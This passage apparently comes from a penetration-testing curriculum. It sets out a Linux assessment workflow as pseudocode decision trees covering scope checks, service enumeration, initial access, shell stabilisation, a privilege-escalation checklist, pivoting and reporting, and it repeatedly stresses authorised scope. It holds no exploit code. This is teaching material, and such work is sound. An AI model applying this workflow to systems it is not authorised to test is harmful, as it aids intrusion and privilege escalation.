- **Wordlist discovery:** Gobuster, FFUF, and Feroxbuster try likely names and paths. Compare results with a baseline because some sites return the same page for missing paths.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **Nmap** — Scans ports and identifies services. Use its saved output to keep a record and choose targeted follow-up checks.
- **RustScan** — Finds candidate open TCP ports quickly, then can pass them to Nmap. Use it for discovery and Nmap for detail.
- **FFUF / Gobuster / Feroxbuster** — Search for web paths or hostnames using wordlists. Use them to find candidates; compare with a normal response and verify manually.
- **Searchsploit** — Searches a local exploit index for matching product/version clues. Use it to find references, not to assume a match is safe or applicable.
- **AutoRecon** — Runs multiple enumeration commands and stores their output. Use it to save time, then inspect and verify the results yourself.
- **tee** — Shows command output and saves a copy to a file. Use it to preserve scan results for later review.

</details>

</details>

## Linux Module 12: Assessment Workflow

<details>
<summary>Expand module notes — 12 — Linux Assessment Workflow</summary>

**Related concepts:** [01 — Reconnaissance & OSINT](#linux-module-01-reconnaissance-and-osint) · [02 — Scanning & Service Enumeration](#linux-module-02-scanning-and-service-enumeration) · [03 — Web Application Testing](#linux-module-03-web-application-testing) · [04 — Exploitation & Initial Access](#linux-module-04-exploitation-and-initial-access) · [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets) · [06 — Linux Privilege Escalation](#linux-module-06-privilege-escalation) · [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [10 — Linux Pivoting & Tunneling](#linux-module-10-pivoting-and-tunneling) · [11 — Linux Automation & Tooling](#linux-module-11-automation-and-tooling)

**Purpose:** Follow evidence in a fixed order. Do not jump to privilege escalation before confirming the operating system, access level, and attack surface.

**Scope gate:** Continue only when the target, host, network range, and permitted techniques are explicitly in scope.

## 1. Start with scope and target identification

```txt
IF target is in scope
    THEN record IP, hostname, domain, and allowed range
ELSE
    STOP — do not scan or interact
```

Open: [01 — Reconnaissance & OSINT](#curriculum)

## 2. Discover hosts and services

```txt
IF hostname/domain is known
    THEN perform DNS, WHOIS, certificate and virtual-host discovery
ELSE
    record the supplied IP and identify reachable hosts

IF host responds
    THEN scan all TCP ports, then assess relevant UDP services
ELSE
    verify target address, route, host-discovery filtering and scope
    do not assume the host is offline
```

Open: [02 — Scanning & Service Enumeration](#curriculum)

## 3. Follow the service branch

```txt
IF HTTP/HTTPS is open
    THEN enumerate technologies, paths, parameters, sessions, APIs and access controls
ELSE IF SSH is open
    THEN identify version, authentication methods and permitted access
ELSE IF SMB/Samba is open
    THEN enumerate protocol, shares and authorised access
ELSE IF FTP is open
    THEN check banner, anonymous access and permitted files
ELSE IF NFS is open
    THEN enumerate exports and mount only authorised shares
ELSE IF database/mail/DNS/other service is open
    THEN use the matching protocol-specific checks
ELSE
    revisit full-port and UDP results; validate scan assumptions
```

Open: [03 — Web Application Testing](#curriculum) · [02 — Service Enumeration](#curriculum)

## 4. Decide whether initial access is justified

```txt
IF a web weakness is confirmed
    THEN validate impact and test the relevant path within scope
ELSE IF a service vulnerability is confirmed for the exact version/configuration
    THEN verify the finding and select a matching lab-safe exploit
ELSE IF valid credentials or keys are discovered
    THEN identify the account and test only exposed, authorised services
ELSE IF no weakness is confirmed
    THEN return to enumeration; do not guess or launch unrelated exploits
```

Open: [04 — Exploitation & Initial Access](#curriculum) · [05 — Linux Credential Attacks & Secrets](#curriculum)

## 5. Confirm the shell and operating system

After obtaining a shell, identify the host before choosing a privilege-escalation path.

```bash
whoami
id
hostname
uname -a
cat /etc/os-release
pwd
ip addr
ip route
```

```txt
IF /etc/os-release and Linux kernel information confirm Linux
    THEN continue with the Linux privilege-escalation workflow
ELSE
    STOP this Linux path and use the correct operating-system notes
```

Open: [06 — Linux Privilege Escalation](#curriculum)

## 5A. Stabilise the Linux shell

```txt
IF tty reports an interactive terminal
    THEN check terminal size, TERM and shell behaviour
ELSE IF python3 is installed
    THEN request a PTY using the approved shell-stabilisation method
ELSE IF script is installed
    THEN use it as the documented fallback
ELSE
    keep commands simple; do not assume job control or terminal editing works

IF the shell becomes interactive
    THEN verify with tty, stty -a and a harmless command
ELSE
    continue with non-interactive-safe enumeration
```

Open: [04 — Exploitation & Initial Access — Python PTY and shell checks](#curriculum)

## 6. Linux privilege-escalation decision tree

```txt
START: low-privilege Linux shell

IF sudo -l shows an allowed command
    THEN inspect its exact arguments, environment and security restrictions
ELSE IF SUID/SGID binaries are unusual
    THEN identify owner, permissions, binary purpose and safe abuse conditions
ELSE IF file capabilities are present
    THEN inspect capability, owning binary and execution context
ELSE IF cron/systemd/service files are writable or misconfigured
    THEN verify who executes them and whether the path is actually reachable
ELSE IF PATH or environment variables influence privileged execution
    THEN verify the caller's environment and command resolution
ELSE IF credentials, SSH keys or secrets are exposed
    THEN validate account, key permissions and permitted reuse
ELSE IF Docker/LXC/LXD or another container runtime is accessible
    THEN assess group membership, socket permissions and host boundary
ELSE IF NFS/mounts or shared paths are misconfigured
    THEN inspect export options, mount flags and write access
ELSE IF kernel/package weakness is suspected
    THEN verify exact kernel, distribution, patch level and exploit prerequisites
ELSE
    run focused enumeration and record the negative findings
```

Open: [06 — Linux Privilege Escalation — 28-module guide](#curriculum)

**Order rule:** Check configuration and identity-based paths first. Treat kernel exploitation as a last resort after confirming version, patch state, architecture and prerequisites.

## 7. After every privilege change, enumerate again

```txt
IF identity or privileges changed
    THEN repeat whoami, id, groups, sudo -l and host/network checks
ELSE
    preserve the current evidence and continue the relevant branch

IF new users, credentials, processes, services, routes or mounts appear
    THEN investigate only the new lead
ELSE
    stop repeating unchanged commands
```

Open: [09 — Linux Post-Exploitation & Internal Enumeration](#curriculum)

## 8. Decide whether pivoting is required

```txt
IF routes, interfaces, local services or evidence identify an in-scope internal host
    THEN map the route and select SSH forwarding, SOCKS or an approved tunnel
ELSE
    do not create a tunnel; finish host-level enumeration

IF tunnel is established
    THEN verify reachability to the specific internal service
ELSE
    troubleshoot route, listener, bind address, firewall and tunnel direction
```

Open: [10 — Linux Pivoting & Tunneling](#curriculum)

## 9. Use automation only after defining the question

```txt
IF manual enumeration is repetitive or broad
    THEN run a trusted Linux enumeration tool and save output
ELSE
    use native commands for the specific question

IF a tool reports a possible weakness
    THEN reproduce it manually and capture evidence
ELSE
    record the result and continue with the next branch
```

Open: [11 — Linux Automation & Tooling](#curriculum)

## 10. Evidence, reporting and stop conditions

- Record command, timestamp, target, output, interpretation and next action.
- Separate confirmed findings from hypotheses.
- Prove access with the minimum safe evidence; avoid unnecessary data access.
- Stop when the authorised objective is met, scope is exhausted, or no new evidence is produced.
- Remove lab-created files, tunnels and test changes when permitted; document anything that cannot be safely reverted.

## Universal decision loop

```txt
OBSERVE
  ↓
CLASSIFY THE RESULT
  ↓
IF evidence confirms a path → FOLLOW THE LINKED MODULE
ELSE → CHECK ASSUMPTIONS → TRY A RELEVANT FALLBACK
  ↓
VERIFY THE RESULT
  ↓
UPDATE THE ATTACK NOTES
  ↓
REPEAT UNTIL OBJECTIVE OR STOP CONDITION
```

**Golden rule:** Every branch must be evidence-led. A command is not a finding; validate its output before moving to the next step.

</details>

